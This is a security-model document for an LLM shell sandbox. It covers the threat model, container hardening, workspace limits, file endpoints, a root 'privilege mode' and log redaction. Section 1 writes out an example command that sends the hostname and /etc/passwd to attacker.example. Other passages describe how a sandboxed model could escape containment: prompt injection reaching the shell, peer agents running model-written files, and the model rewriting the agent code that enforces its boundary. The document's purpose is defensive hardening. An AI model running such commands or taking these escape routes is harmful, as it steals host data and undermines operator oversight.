# Security Model

This document describes what the sandbox is and isn't, the threat surface,
and the controls that ship in the box. Read this before exposing the
service on a public network.

## Status — v2.14 (post-audit, released)

The v1.x release was a pet project. v2.x is production-shaped. v2.3 was
the first wave-2 audit approval, v2.4.0 closed three
sandbox-recommendations from the bot-side Qwen 3.8-Max review of the
combined `llama.cpp_telegram` + `bash-sandbox` deployment, and every
release since has been a wave of its own — each one a checklist, each
finding measured against the code before it was believed. The controls
below are the ones that ship **now**; the CHANGELOG has the history.

Two of them are newer than the rest and matter most to a reader who has
not seen this file before: the MCP door is a **second door to the same
tools**, and the exec limit is an **hour**.

| Control | v1 | v2.14 | Notes |
|---------|----|------|-------|
| `import re` in agent_api.py | ❌ missing | ✅ present | v1 would crash on every successful command |
| Path-traversal protection in `cwd` | ❌ none | ✅ `os.path.realpath` + workspace whitelist | blocks `..` and symlinks |
| Bearer-token auth on proxy | ❌ none | ✅ `OPENAPI_PROXY_TOKEN` (constant-time compare) | required, proxy 503s if unset |
| Bearer-token auth on sandbox-agent | ❌ none | ✅ `AGENT_TOKEN` (the proxy's token, or `AGENT_INBOUND_TOKEN`) | required, agent 503s if unset |
| CORS allowlist | ❌ `["*"]` | ✅ opt-in via `OPENAPI_PROXY_CORS_ORIGINS` | off by default |
| Container runs as non-root | ❌ `user: root` | ✅ `user: 1000:1000` | |
| `read_only` root filesystem | ❌ `false` | ✅ `true` + tmpfs for `/tmp`, `/run` | |
| Dropped capabilities | ❌ default | ✅ `cap_drop: [ALL]` | no caps re-added |
| `no-new-privileges` | ❌ off | ✅ on | blocks setuid binaries |
| Resource limits | ❌ none | ✅ `mem_limit`, `cpus`, `pids_limit` | kills fork-bombs at 256 PIDs (`AGENT_PIDS_LIMIT` raises it) |
| SSH host allowlist | ❌ `accept-new` for any host | ✅ `OPENAPI_PROXY_SSH_ALLOWLIST` (CIDR/hostname) | empty = disabled |
| SSH `-o` option whitelist | ❌ | ✅ `SSH_SAFE_OPTIONS` (10 safe keys) | LocalCommand / LocalForward / DynamicForward all rejected |
| SSH `-i` identity file | ❌ | ✅ refused outright (v2.11.0) | a path check cannot be made atomic with the call that opens the file |
| Per-WebSocket session | ❌ shared global | ✅ unique `ws-<hex>` per connection | closes cross-user leak |
| WebSocket idle timeout | ❌ | ✅ `OPENAPI_PROXY_WEBSOCKET_IDLE_TIMEOUT` (default 300s) | forgotten tabs no longer pin a tmux session |
| WebSocket token via subprotocol only | ❌ | ✅ `Sec-WebSocket-Protocol: bearer.<token>` | query-param token rejected, no reverse-proxy log leak |
| Singleton httpx client | ❌ per-request TCP handshake | ✅ `lifespan` + connection pool | fixes ephemeral-port exhaustion |
| /capture endpoint (no shell wrapper) | ❌ | ✅ | WebSocket poll no longer spawns bash per tick |
| Persistent session registry | ❌ in-memory only | ✅ JSON file on `/workspace` | survives container restart |
| Startup reaper for stale sessions | ❌ | ✅ `_reap_dead_sessions` in lifespan | phantom sessions removed on boot |
| Structured logging | ❌ | ✅ JSON-formatted `logger.info` with sid/cmd_len/cmd_preview/exit/duration | audit-ready |
| Command preview in log (cmd content) | ❌ | ✅ `cmd=%r` (200-char preview + `+N bytes` suffix), secret-shaped values redacted | sandbox-recommendations #C1, review #H1 |
| Rate limiting | ❌ | ✅ token-bucket per token, LRU-evicted | `OPENAPI_PROXY_RATE_LIMIT_RPM`, `OPENAPI_PROXY_RATE_LIMIT_MAX_KEYS` |
| Open WebUI DB in named volume | ❌ bind-mount into `/workspace` | ✅ `open-webui-data` named volume | LLM can no longer `rm -rf` the chat DB |
| Metrics endpoint | ❌ | ✅ `/metrics` on both services, bearer token required | no open endpoint on a published port |
| Coverage threshold in CI | ❌ measured the tests | ✅ `fail_under = 85` on the **sources** (`tests/*` omitted) | the old gate counted the test files and could not fall below 74 % |
| Model-facing read budget (MCP) | ❌ none | ✅ `AGENT_MCP_MAX_READ_BYTES` (1 MiB default, 64 MiB ceiling) | these bytes land in a prompt, not in a file on disk |
| Host-header check (MCP) | ❌ none | ✅ opt-in via `AGENT_MCP_ALLOWED_HOSTS` | off by default — the bearer token is the guard; with it on, a foreign Host is refused with 421 |
| Exec limit | ❌ 600 s | ✅ 3600 s (`MAX_TIMEOUT`) | an hour is a long time to hold a worker — see docs/CONFIGURATION.md |
| The file door opens inside the workspace | ❌ path check only | ✅ opened relative to the workspace descriptor, every component with `O_NOFOLLOW` | a symlinked directory is refused (409), not followed |
| Ruff B-rules SAST in CI | ❌ | ✅ `ruff check . --select B` | replaces Bandit |
| Gitleaks secret scan in CI | ❌ | ✅ | |
| CodeQL (default setup) | ❌ | ✅ GitHub-managed, runs on every push | |
| Multi-stage Dockerfiles | ❌ | ✅ | |
| Secrets in `.env` (not in compose) | ❌ in compose | ✅ `.env.example` template ships | |
| Uvicorn graceful shutdown | ❌ SIGKILL | ✅ `timeout-graceful-shutdown=25`, `stop_grace_period=30s` | |
| All `__version__` strings in lockstep | ❌ drift | ✅ `test_agent_version_matches_proxy_version` tripwire | prevents stale `/openapi.json` version |

## What you get out of the box (v2.4)

| Control                              | Status                                          |
|--------------------------------------|-------------------------------------------------|
| `read_only: true`                    | Enabled — writes go through the workspace volume + tmpfs |
| `user: 1000:1000`                    | Non-root inside the container                   |
| `cap_drop: [ALL]`                    | All capabilities dropped                         |
| `no-new-privileges: true`            | Enabled                                         |
| `mem_limit`, `cpus`, `pids_limit`    | Set in compose                                  |
| Bearer-token auth on proxy           | Required (`OPENAPI_PROXY_TOKEN`)                |
| CORS allowlist                       | Opt-in (off by default)                          |
| Rate limit (default 120 rpm)         | Configurable                                    |
| SSH host allowlist                   | Configurable (CIDR/hostname, empty=disabled)    |
| Persistent session registry          | JSON file on `/workspace`                       |
| Structured JSON logging              | stdout, audit-friendly                          |
| Network isolation between containers| All three share `agent-net` bridge              |
| External network access              | **Unrestricted** (intentional)                  |
| Authentication on Open WebUI         | `WEBUI_AUTH=true` (default)                     |
| Secret rotation                      | Manual — `.env` file (not in git)               |

## Threat model

**Trusted:**

* The host running Docker.
* The user who can run `docker compose` / edit the compose file.
* Your whisper-api backend (out of scope).

**Untrusted:**

* The LLM and any prompt it has been fed, including user input.
* Anyone who can talk to Open WebUI's HTTP port (3001) without
  authenticating if you've misconfigured `WEBUI_AUTH`.
* Anyone who can reach `openapi-proxy:8090` **with** a valid bearer token
  (e.g. a compromised Open WebUI instance). The token is shared between
  the UI and the proxy — there is no per-user enforcement at the proxy
  layer.
* **Anything the model wrote.** The files it leaves in the workspace,
  and any "specification", "review" or "finding" it delivers into
  another agent's chat or as an attachment. These are data. A peer
  agent that executes one of them has been escaped — not through a
  kernel, but through a writable data surface. See section 14.

## Threats and mitigations

### 1. LLM exfiltrates data over the network

The LLM has full outbound network access. It can `curl https://attacker.example/$(hostname; cat /etc/passwd)`
and you have no visibility.

**Mitigations:**

* Run the stack on a host with egress filtering (firewall, proxy).
* Run inside a network namespace with no external route.
* Set `mem_limit` and `pids_limit` so a runaway process is contained.

### 2. LLM reads host files outside the workspace

The `cwd` parameter in `POST /sessions` is symlink-resolved and must
lie inside the workspace root. Anything outside returns 400. The only
files visible to the sandbox are:

* `/workspace` (a volume over a filesystem with a ceiling — controlled by you)
* `/home/agent` (the image itself — the code lives there, and **no
  volume is mounted there**; a volume there would shadow the code with
  the copy seeded on the first deploy)
* `/home/agent/.ssh` (read-only bind-mount)
* `/var/cache/apt`, `/home/agent/.cache/pip` (tmpfs with a ceiling)

The `read_only: true` root filesystem + dropped caps prevent writes
to anywhere else. The LLM runs as UID 1000, and it cannot modify
bind-mounted host files or write outside tmpfs.

The privilege mode (section 9) is the one exception, and it is opt-in:
a command can become root inside the container, and with
`AGENT_READ_ONLY=false` that root can write to the container's own
filesystem. It still cannot reach anything outside the container —
the boundary does not move.

### 3. LLM uses the SSH key to access your fleet

`/home/agent/.ssh` is mounted read-only. The LLM cannot modify keys on
the host. It **can** use them to authenticate to other hosts.

The v2.1 release adds a per-host allowlist via `OPENAPI_PROXY_SSH_ALLOWLIST`
which restricts the `ssh <host>` shortcut. Direct `ssh` invocations from
inside the sandbox still bypass this — that's by design (the LLM is
inside a real shell). Mitigations:

* Use dedicated, scoped keys in `/opt/agent-workspace/.ssh/`.
* If you don't need outbound SSH, remove the mount entirely.
* Treat the agent's SSH identity as semi-trusted.
* The shortcut refuses `-i <identity>` (v2.11.0): an identity path
  cannot be validated atomically with the ssh call that opens it, so
  the flag is not offered rather than checked and raced.

### 4. LLM fills the disk

**The sandbox's storage is capped, and the host's disk is out of reach.**

The workspace is a **named volume** (`owbs-workspace`) whose driver
binds a host path (`AGENT_WORKSPACE_PATH`), and that path is the mount
point of an ext4 filesystem living in a file of `AGENT_WORKSPACE_SIZE`.
The file cannot grow: the filesystem runs out of space, the write
fails with `ENOSPC`, and the file door answers **507**. The host's disk
pays the workspace's high-water mark — the file is sparse when it is
made, and after the workspace has held a lot the file keeps those blocks
(ext4 does not punch holes in the file it lives in), so the ceiling is
the most the host can ever lose to the sandbox. Every other path the
sandbox may
write is a tmpfs with a ceiling, and the sum of those tmpfs stays below
the container's `mem_limit`.

Measured on the production host before v2.16.0: the workspace was a
read-write bind of `/opt/telegrambot/sandbox-workspace`, and that
directory was on the **same ext4 partition the whole host lives on**
(`nvme0n1p4`, 1.8 T, 94 % used, 106 G free). A `dd` in the sandbox
therefore filled the operator's disk — and unlike a wiped `/etc`, that
damage does not die with the container: a reset brings `/etc` back and
does not bring a disk back.

The same `dd` now fails with `ENOSPC` inside the workspace's own
filesystem, and the host's disk is none the wiser. The ceiling is
exact, and it comes from the filesystem rather than from Docker: there
is no per-volume quota in compose, and `--storage-opt size` only ever
worked with the devicemapper storage driver, which Docker no longer
ships. `tools/setup-workspace.sh` makes the filesystem; the volume
binds its mount point.

Two things follow from the bound, and both are worth knowing:

* **The workspace is on disk, and it survives a container recreate.**
  The files the model wrote are still there after a restart, and so is
  the session registry. (Between v2.16.0 and v2.17.0 the workspace
  was a tmpfs, and neither was.)
* **The tmpfs sizes are charged against `mem_limit`.** The sum of the
  mounts has to stay below it, or the OOM killer stops the container
  before its own ceiling is reached.

**The image survives the host; the mount does not.** The mount is a
fact about the running kernel: after a reboot of the host the image is
intact and nothing is mounted, so the directory the volume binds is an
ordinary directory on the host's partition again — and a directory has
no ceiling. The failure is loud, but it is loud in the worst way: the
daemon starts the containers at boot, every container binds the *plain
directory* underneath the mount, and the agent refuses to serve against
a ceiling it was not given. The container exits, the daemon restarts
it, and the bind is not re-made — the crash loop is permanent until
somebody removes the container and starts it again.

Measured on the production host, 2026-12-03: the host rebooted at
03:58, the daemon started the containers at 03:58:21, the workspace's
filesystem was mounted at 03:58:22, and both agents crash-looped with
443 restarts. The agent's log named the size it was looking at —
`1933268516864 bytes, not the 4294967296 bytes that were asked for
(4g)` — 1.76 TiB, the host's own partition. The guard was right. The
order was wrong.

Three things keep it loud instead of quiet:

* the mount is **not** put into the host's `/etc/fstab`, but it is
  part of the host's boot in a way that is written down: the unit
  `tools/owbs-workspace.service` says `Before=docker.service`, so the
  ceiling is mounted before the daemon starts the containers, and
  `PartOf=docker.service`, so it is re-asserted when the daemon is
  restarted. A unit in the repository is reviewable; a line in
  `/etc/fstab` is neither;
* **the second occurrence, and what it cost.** Measured on the
  production host, 2026-12-05: the host rebooted at 20:11 MSK, the
  daemon started the containers at 20:12, and the bot's sandbox agent
  crash-looped **263** times. The ceiling was not mounted, because the
  unit that mounts it had been installed by hand under ONE name for TWO
  deployments that share the host: the second installation overwrote the
  first, and the bot's workspace was left with no unit at all. The
  repair of 2026-12-03 fixed the ORDER but not the OWNERSHIP, and a
  repair that is not in the deploy path is a repair the next deployment
  undoes. Since v2.33.0 the unit is installed by
  `tools/install-workspace-unit.sh` — its name comes from the
  workspace's path, so two deployments have two units — and
  `tools/recreate.sh` installs it as part of the deploy, so a
  deployment cannot exist without a boot owner for its ceiling;
* the agent compares the size of the filesystem it is looking at with
  the ceiling the deployment declared (`AGENT_WORKSPACE_SIZE`), and
  **refuses to serve** when they disagree. A plain directory on the
  host's partition is a different size, so the container does not come
  up working against the host's disk: it comes up refusing, with the
  reason in its log. A deployment that declares no ceiling is not
  checked by this — the check is about a ceiling that was promised.

The boundary the mount carries (`nosuid`, `nodev`) is the same in both
cases — it is a property of the mount, not of the way it was made.

**A bigger ceiling grows the workspace, and the files stay.** The
ceiling is the size of the image file, and the image file is the disk
of the filesystem inside it, so raising the ceiling is the same disk
with more room: the file grows, the loop device follows, and the
filesystem is resized under the mount that is already there. It used to
make a new filesystem instead, and that threw the agent's work away —
the loss looked like "the sandbox wipes itself on restart", which was
wrong about the cause and right about the pain. A *smaller* ceiling is
refused, and refusing needs no privileges: the decision belongs to a
human, because shrinking means deciding what to throw away.

And one property of the filesystem itself, which the move to the disk
would have taken away with it:

* **The workspace is mounted `nosuid,nodev`.** The workspace's root
  directory is mode 1777 — any host user can reach it — and in the
  privilege mode the agent can become uid 0 inside the container,
  which is uid 0 on the host (no user namespace remaps it). Without
  `nosuid`, a binary dropped in the workspace with the setuid bit set
  is a **setuid-root file that lives on the host's disk**, and whoever
  runs it gets the host's root. The tmpfs the workspace used to be
  carried both flags; the filesystem on the disk carries them too.
  `tools/setup-workspace.sh --check` reads the options of the mount
  that is **there** (not the script's own text), refuses a workspace
  that does not carry them, and a deployment that runs the script
  remounts an older workspace with them. Measured on the production
  host before this was fixed: the mount carried `rw,relatime`, and
  `chmod u+s` inside the workspace worked.

**The ceiling is a fact only while the filesystem is mounted.** The
workspace is a volume over a *mount point*, and the ceiling is the
filesystem that is mounted on it. When the mount is gone, the path is
a plain directory on the host's disk and the volume still binds it —
the container then starts on the host's partition (1.8 TB instead of
the 4 GB that were promised), and the agent refuses to start, because
the ceiling check measures the filesystem and finds the wrong one.

That is not a corner case: a container that is **removed** takes the
host mount with it, because Docker cleans up the mounts it made. So a
deployment that mounts the filesystem and then recreates the containers
unmounts the filesystem on the way, and the new container binds the
plain directory. Measured on the production stand on 2026-11-03: the
deploy was ordered "mount the filesystem, then start the stack", the
agent container was recreated, the filesystem went away with it, and the
new container came up on the host's disk and refused to start — with
the service down.

Two rules follow, and both are now enforced rather than remembered:

* **the order is: stack down, filesystem mounted, stack up.** Nothing
  removes a container after that point, so the mount is still there
  when the bind is resolved;
* **`tools/check-workspace-volume.sh` refuses a path that is not an
  ext4 filesystem**, before the stack is started. The check runs while
  the deployment can still stop, instead of letting the agent find out
  with the service already down.

**And the repository's own paths follow that order now.** They did not,
and the gap between the rule and the code was the whole defect:
`make restart` ran `up -d --build --force-recreate`, which removes the
container and starts the new one in one command — the mount cannot be
made in between, so a restart took the ceiling with it. `tools/recreate.sh`
is the order in one place: remove the container, make the mount, start
the container. `make restart` goes through it, and so does every
recreate in the CI. The ceiling it mounts is not a default in the
script but a value the deployment passes in, so the script cannot
quietly work on a different workspace than the one the agent was told
about.

**And the ceiling is declared on the paths that have one.** The agent
checks the filesystem it is looking at against the ceiling the
deployment promised — but only a deployment that declared one is
checked, and the default stack declares none, so the check never ran
where the ceiling actually was. `make up`, `make restart` and the CI
declare it now, from the same values the workspace is made of.

One surface is still unbounded, and it is the privilege mode's fourth
setting: `AGENT_READ_ONLY=false` makes the container's root filesystem
writable, and the writable layer lives on the host's disk with no quota
on it. Compose has no per-container storage quota, so a privileged
deployment with a writable root **cannot** bound its own storage. That
is the price of a root that can really write, and it is the operator's
call — the workspace, where the agent's files actually live, is bounded
either way.

**Installing a python package is a disk write like any other.** The
image ships pip (v2.18.0), so the model does not have to install a
package manager first — and the packages that come up most are already
there, which removes a whole class of "spend the command's timeout on
apt-get" at a stroke. The ceiling still applies: the preinstalled tree
and the wheelhouse are part of the **image** (read-only, and not part
of the workspace's budget), while anything the model installs for
itself lands in a virtual environment inside the workspace — inside the
filesystem with the ceiling. The one way around that is
`--break-system-packages` in a deployment with a writable root
(`AGENT_READ_ONLY=false`), which writes into the unbounded layer
described above. That is the same trade as any other privileged write:
the boundary is the container, not the workspace.

### 5. LLM spawns long-running processes

`tmux` keeps them alive forever. They consume memory and PIDs.

**Mitigations:**

* `pids_limit: 256` caps total processes in the container.
* `mem_limit: 2g` caps total memory.
* Add a periodic janitor that kills tmux sessions older than N hours
  (not yet implemented — see [docs/CONFIGURATION.md](CONFIGURATION.md)
  for how to add it as a cron job).

### 6. Token leak via `TOOL_SERVER_CONNECTIONS`

The `TOOL_SERVER_CONNECTIONS` env var in `docker-compose.yml` embeds
the `OPENAPI_PROXY_TOKEN` so Open WebUI can authenticate. Anyone with
`docker inspect` on the Open WebUI container can extract it.

**Mitigations:**

* Treat the Open WebUI container as sensitive (root-only access).
* Rotate the token by editing `.env` and running
  `docker compose up -d --force-recreate open-webui openapi-proxy`.
* For multi-tenant deployments, swap Open WebUI's shared token for
  per-user JWTs (out of scope for this repo).

### 7. Cross-user data leak via WebSocket

In v1 the WebSocket endpoint used a fixed `session_id = "openwebui-ws"`,
so two users opening the terminal would see each other's output. v2.1
generates a unique `ws-<hex>` per connection and tears down the
tmux session when the connection closes.

### 8. The file door (`/files`, `/files/meta`, `POST /files`, `DELETE /files`)

The binary door hands out the raw bytes of a workspace file, `POST /files`
puts a file in, and `DELETE /files` removes one. Two things about it:

* **It is not a security boundary.** The workspace scope is hygiene: the
  model already has a shell in the same workspace and can read and remove
  the same files with `cat` and `rm`. Anyone who can call `/files` with a
  valid token could already run `rm`.
* **It is a destructive capability, and the bearer token is the only
  guard.** A token holder can delete files in the workspace. That is
  intentional — the sandbox is a scratchpad, and the delivery path
  removes the file it delivered — and it is bounded by the workspace
  scope: outside it the delete is refused with a 400, and a symlink
  pointing out of the workspace is resolved and refused before anything
  is removed.

**How the containment check is written.** The path is resolved with
`os.path.realpath` (so `..` and symlinks are gone) and compared with
`startswith(<workspace root><separator>)`. The separator is part of the
prefix on purpose: a check written as `startswith(<root>)` cannot tell
`/workspace` from a sibling directory called `/workspace-evil`, and a
sibling directory is a real place on the disk where a file can sit. With
the separator, and after the resolution, the check is equivalent to the
`commonpath` check it replaces — not weaker, not stronger — and it is
written in a form a reviewer and a static analyser can both follow.

The same check is used for the file door and for `cwd`; the difference
between them is the order of the two questions. The file door asks
"is this a regular file inside the workspace?" and answers 400 when it
is not. The `cwd` check asks the same question about a directory, and
the answer is the 400 that `POST /sessions` returns for a path outside
the workspace.

**How the file is opened.** The check above is a check of a *name*, and
a name can be changed between the check and the open — the workspace
is writable by the agent, so that race is real. `O_NOFOLLOW` alone does
not close it: the flag guards the **last** component only, and the
kernel follows a substituted *directory* on the way to it. The file
door therefore opens the vetted path **relative to a directory
descriptor** of the workspace, one component at a time: the root is
opened with `O_DIRECTORY|O_NOFOLLOW` and pinned, every intermediate
component is opened with `O_DIRECTORY|O_NOFOLLOW` relative to its
parent's descriptor, and the last one with `O_NOFOLLOW` relative to
the last directory. A component that is a symlink fails the open
(`ELOOP`, or `ENOTDIR` when the component was a directory a moment
ago) and the door answers `409` — "the file was replaced while it was
being opened". The file that is served is the file that was vetted, by
construction and not by timing. The size in the MCP answer comes from
the same descriptor (`fstat`), so the size and the bytes cannot
disagree.

This is a hygiene guarantee, not a privilege boundary: the bash door
reads the same bytes with the same uid, so nothing is gained here that
the shell did not already have. What is gained is a promise the door
can actually keep.

**The way in is a door of the same kind.** `POST /files` writes a file
into the workspace, and it is guarded the same way: the bearer token, the
workspace scope (a path outside it is refused with a 400, and the parent
directory is resolved and checked before a byte is written), and the size
limits. Three things about it are worth stating plainly:

* **It is not a security boundary either.** The model has a shell in the
  same workspace and can write the same files with `cat >`. Anyone who can
  call `POST /files` with a valid token could already write a file there.
* **It never overwrites and never deletes.** A file with that name is
  already in the sandbox, the upload is refused with a **409**, and the
  file that is there stays exactly as it was. A delivery that removes
  what it was not told to remove is a surprise, and the surprise is what
  the user has to undo. The check happens twice - before the bytes are
  read and again after they land - because the workspace is writable by
  the agent and a file can appear while an upload is in flight.
* **The bytes are streamed, not buffered.** The body is written to disk
  as it arrives, and the ceiling is enforced *while* it arrives, so an
  oversized upload never becomes fifty megabytes of garbage on the disk
  and the proxy's memory use does not depend on the file's size. The
  write is atomic: the bytes land in a temporary file in the target's own
  directory and only a complete file is moved onto the target name, so a
  client can never catch a half-written file under that name.

Two limits, and they are different numbers: the **file policy**
(`AGENT_BINARY_LIMIT`) says how large a file may be in the sandbox, and
the **transport ceiling** (`AGENT_UPLOAD_MAX_BYTES`,
`OPENAPI_PROXY_UPLOAD_MAX_BYTES`) says how many bytes are read before
the request is refused. The ceiling has to be at least the policy, or
the transport refuses an upload the door itself would have accepted - and
refuses it with the vaguer of the two answers.

One honest detail: the temporary file of an in-flight upload lives in the
target's own directory under a dot-name, so a model with a shell in the
same workspace can see a file that is still arriving. That is the same
"this is not a boundary" fact, stated for the upload instead of hidden.

The file door is deliberately **not** rate limited: a per-minute request
budget would break a chunked transfer for a reason that has nothing to
do with the transfer. The bearer token and the workspace scope are the
controls.

The door also **tells the truth about permissions**. It opens the file
before the response starts, so a file the agent's own process cannot
read — one a root-owned command created with `umask 077` — is a **403**
with a message that names the cause, not a 200 that promises N bytes
and then delivers none. The alternative is worse than ugly: the client
sees a short read, calls it a broken connection, and blames the
side-car for being unreachable when the side-car is perfectly fine.

### 9. The privilege mode: `sudo su` inside the sandbox

> **This is for private deployments in secured environments only.**
> A stock deployment must not turn it on. The sandbox runs code whose
> input may be hostile — a prompt injection that reaches the shell is
> the threat model of every other section in this document — and the
> privilege mode gives that code **root inside the container**.

Off by default. A stock image has **no `sudo`** and no setuid binary
that could help, the container runs with an **empty capability bounding
set** and **no-new-privileges** on. A command cannot become root,
because there is nothing to become root *with*.

Turning it on takes four settings. Three of them make the escalation
work at all — the first one alone is a broken half. The fourth does
not: it decides whether the root is *useful*:

| Setting | Where | What it does |
|---|---|---|
| `AGENT_ALLOW_SUDO=1` | the sandbox's environment | the image is built with `sudo` and a `NOPASSWD` rule for the agent's user |
| `AGENT_NO_NEW_PRIVILEGES=false` | the sandbox's environment | the kernel stops ignoring the setuid bit, so `sudo` can elevate at all |
| `AGENT_CAP_DROP=SYS_ADMIN` | the sandbox's environment | the capability bounding set is no longer empty, so the process can hold `CAP_SETUID` and `su` can change the user |
| `AGENT_READ_ONLY=false` | the sandbox's environment | the container's root filesystem is writable, so the root shell can actually change something |

**The rule: where sudo is on, the root has to be writable.** A root
that cannot write is a half-root, and a half-root is a deployment that
passes every check and fails at the first `apt-get`. So
`AGENT_ALLOW_SUDO=1` together with `AGENT_READ_ONLY=true` is a
contradiction, and `tools/check-posture.sh` refuses it:

```bash
AGENT_ALLOW_SUDO=1 AGENT_READ_ONLY=true  bash tools/check-posture.sh   # refuses
AGENT_ALLOW_SUDO=1 AGENT_READ_ONLY=false bash tools/check-posture.sh   # passes
AGENT_ALLOW_SUDO=0 AGENT_READ_ONLY=true  bash tools/check-posture.sh   # passes (the stock deployment)
```

The check is a refusal, not a fixer: it names the contradiction and
stops, so the decision stays the operator's.

The escalation gives the model a root shell; with a read-only root
filesystem that shell owns the filesystem and cannot change a byte of
it. `apt-get` needs three writable paths
(`/var/lib/apt/lists` for the index, `/var/lib/dpkg` for the package
database, `/usr` for the packages themselves) and gets *"Read-only file
system"* for all three. A model that tries `apt-get install` then
concludes the sandbox is broken, while the deployment is merely a
half-root. The agent announces this at startup, so the operator sees
it before the model does.

`AGENT_CAP_DROP=SYS_ADMIN` is the value to use: Docker does not grant
`CAP_SYS_ADMIN` by default, so dropping it leaves the default
capability set intact — `SETUID`, `SETGID`, `DAC_OVERRIDE` and the rest
— while still denying the one capability that would allow mounts and
namespaces.

**What it gives:** a command in the sandbox can run `sudo su` and gets a
root shell **inside the container**. That is the whole of it. The
agent's own HTTP service keeps running as uid 1000; only the model's
shell escalates. `CAP_SYS_ADMIN` is still absent, so there is no
mount, no namespace trick, and no way out of the container's own
namespaces.

**What it does not give:** the host. The container is the boundary. The
root shell can write anywhere *in the container* that the container's
own filesystem allows — including the workspace, which is a volume over
a filesystem on the host, so that means the files the host shares with
the sandbox. It cannot
reach anything the container cannot see, and it cannot bypass the
host's own permissions on the mount.

**What a writable root filesystem changes — and what it does not.**
`AGENT_READ_ONLY=false` gives the container a writable root layer: the
root shell can install packages, edit `/etc` and modify the agent's own
files under `/home/agent`. It does **not** give the host. The
container's namespaces, capabilities, devices and mounts are exactly
what they were, `CAP_SYS_ADMIN` is still absent, and the writable layer
is the container's own — it is discarded when the container is
recreated, so a modified `/usr` does not survive a redeploy. The
boundary is the container, and the boundary did not move.

**The agent's own code is writable without `sudo` — and a restart runs
it.** Measured on a polygon stack on 2026-11-04: `/home/agent` is
`uid=1000 mode=755` and `agent_api.py` is `uid=1000 mode=644` — owned
by the *model's own uid*. A command in the sandbox therefore rewrites
the agent's code in place: no escalation, no `sudo`. The write lands in
the container's writable layer, and that layer survives `docker
restart` (the container is restarted in place, the layer is not
rebuilt) — so the agent starts the next time on the code the model last
wrote, with the agent's token in its environment. Measured: an agent
whose `agent_api.py` the sandbox had overwritten went into a restart
loop and stopped serving. `docker compose up -d --force-recreate` — the
redeploy path — does discard the layer, and there the change is gone.

So the boundary moves in one place: not out of the container, but *into*
the code that enforces it. With `AGENT_ALLOW_SUDO=1` it moves further,
because the model's shell is root and root rewrites root-owned files
too — there no ownership change helps and the privilege mode itself is
the only lever. The ownership half is fixable in the image: the
agent's modules owned by root, the directory left unwritable by uid
1000. Measured by applying that ownership to a running container: the
agent restarted healthy and imported its modules (they are read, never
written), while the sandbox's write to the directory and to
`agent_api.py` was refused with `Permission denied`.

The CI's deploy job measures it on the *shipped image*, in a posture
where the root filesystem is writable (so the refusal cannot be blamed
on a read-only root) and without sudo (so what is measured is the
stock posture, the model's shell being uid 1000 and nothing else): the
same write has to succeed on the root filesystem and fail with
`Permission denied` on the agent's code.

The stock deployment keeps the root filesystem read-only, and a
deployment that wants the privilege mode should decide deliberately
which half of "root" it wants: escalation, usefulness, or both.

**Verify it after turning it on:**

```bash
docker exec <agent> sh -c 'sudo -n id'      # uid=0(root)
docker logs <agent> | grep -i 'privilege mode'
```

And if the root is meant to be *useful*, verify that too — a root that
cannot write is a half-root:

```bash
docker exec <agent> sh -c 'sudo -n apt-get update'   # E: Read-only file system → the rootfs is read-only
```

**One setting inside sudo is load-bearing.** Sudo runs the command in a
pseudo-terminal of its own by default, and when that pty is torn down the
terminal is reset — and the reset wipes the completion marker the exec
protocol depends on. The command succeeds, its output is right there in
the pane, and the exec still times out and reports nothing. The
sandbox therefore sets `Defaults !use_pty` for sudo, so the command runs
in the same terminal and the marker survives.

That is a property of the exec protocol, not of sudo: **any command that
allocates its own pty** — `less`, `top`, `vim`, `ssh` to a host that
allocates one — resets the terminal the same way. The sandbox's
completion detection reads the painted screen, and a screen that was
reset does not have the marker on it. It is not implemented here (the
robust answer is to read the raw output stream instead of the painted
screen), but it is worth knowing before you conclude that a command
"did nothing" when it actually ran.

**A note on `sudo su` itself.** `sudo su` is an *interactive* root
shell: it takes over the pane and never returns, so the exec times out
the way any interactive command does (`bash`, `python3` without `-c`).
A one-shot root command is `sudo -n su -c 'id'` — or simply
`sudo -n <command>`, which is what the sandbox's own rule is for.

The agent logs a warning at startup when `sudo` is present: either
that the mode is on, or — if the posture does not allow it — exactly
which of the two runtime settings is still in the way. A silent
failure here is the worst outcome: the model would report *"sudo: the
'no new privileges' flag is set"* and the operator would look for a
broken sandbox instead of a missing setting.

**Before you turn it on, read:** the hardening checklist below, and
the trust model section — a root shell in the sandbox is still a
single-token, single-operator design.

### 10. A command cannot read the terminal's input

The agent types a command into an interactive shell and reads the result
out of the pane. The bookkeeping lines that follow the command — the
line that captures its exit code and the line that prints the completion
marker — sit in the terminal's input buffer while the command runs.

Before v2.10.2 a command could read that buffer. `read x` waited for
input and consumed the marker; `apt-get` did the same, and the caller
got a timeout instead of an answer. The command was not attacking
anything: it was reading the only stdin it had.

Now the command runs inside a brace group whose stdin is `/dev/null`. It
reads EOF, the bookkeeping stays in the buffer where the command cannot
reach it, and the answer comes back.

Two consequences worth knowing:

* A command that wants input gets EOF. `cat` with no argument returns
  empty instead of hanging, and an interactive program (`top`, `vim`)
  exits instead of taking over the pane. That is the right answer for
  a one-shot tool, and it is a change: before, those commands ran until
  the exec limit expired.
* A command that contains a brace bash would read as a group delimiter
  (`echo }`) is run unwrapped, exactly as before. Wrapping it would
  change what it means, and a command that means something else is worse
  than a command that waits.

### 11. The log keeps the command — and the command may carry a secret

Every executed command is logged with a 200-character preview of its
text, so that an operator can reconstruct what the model ran. A command
that carries a credential — `export API_KEY=…`, `curl -H "Authorization:
Bearer …"`, `mysql --password …`, `sshpass -p …`, a pasted private key
— would otherwise put that credential into the log file.

**Mitigations:**

* The preview is redacted before it is logged (v2.11.0): the values of
  assignments, flags and `name: value` pairs whose name looks secret,
  the value of an `Authorization:` header, the value of `sshpass -p`
  and PEM private-key blocks are replaced with `[REDACTED]`. The names
  stay, so the log still says what the command was doing.
* The redaction is a safety net, not a guarantee: it matches *shapes*,
  not *meaning*. A credential in a shape it does not know (a bare token
  as a positional argument, say) still reaches the log. Treat the
  agent's log as sensitive and keep it out of places where it does not
  belong.
* The command's *output* is not logged — only its text — so a secret
  the model prints does not reach the log through this path.

### 12. A second protocol on the same sandbox (MCP)

The sandbox also answers the Model Context Protocol, on `POST /mcp`.
The door is not a new capability: the tools are the same ones the HTTP
API exposes, they call the same functions in the same process, and the
containment check is the same check. A caller that can talk MCP can do
what a caller that can talk HTTP can do — no more.

**Mitigations:**

* **One token, one comparison.** The MCP gate and the HTTP gate both
  call the same `_token_ok()`, so a token that opens one door opens the
  other and nothing else does. There is no second, weaker credential
  for MCP, and the MCP SDK's own OAuth machinery is not used — the
  sandbox has one trust boundary and one secret in it.
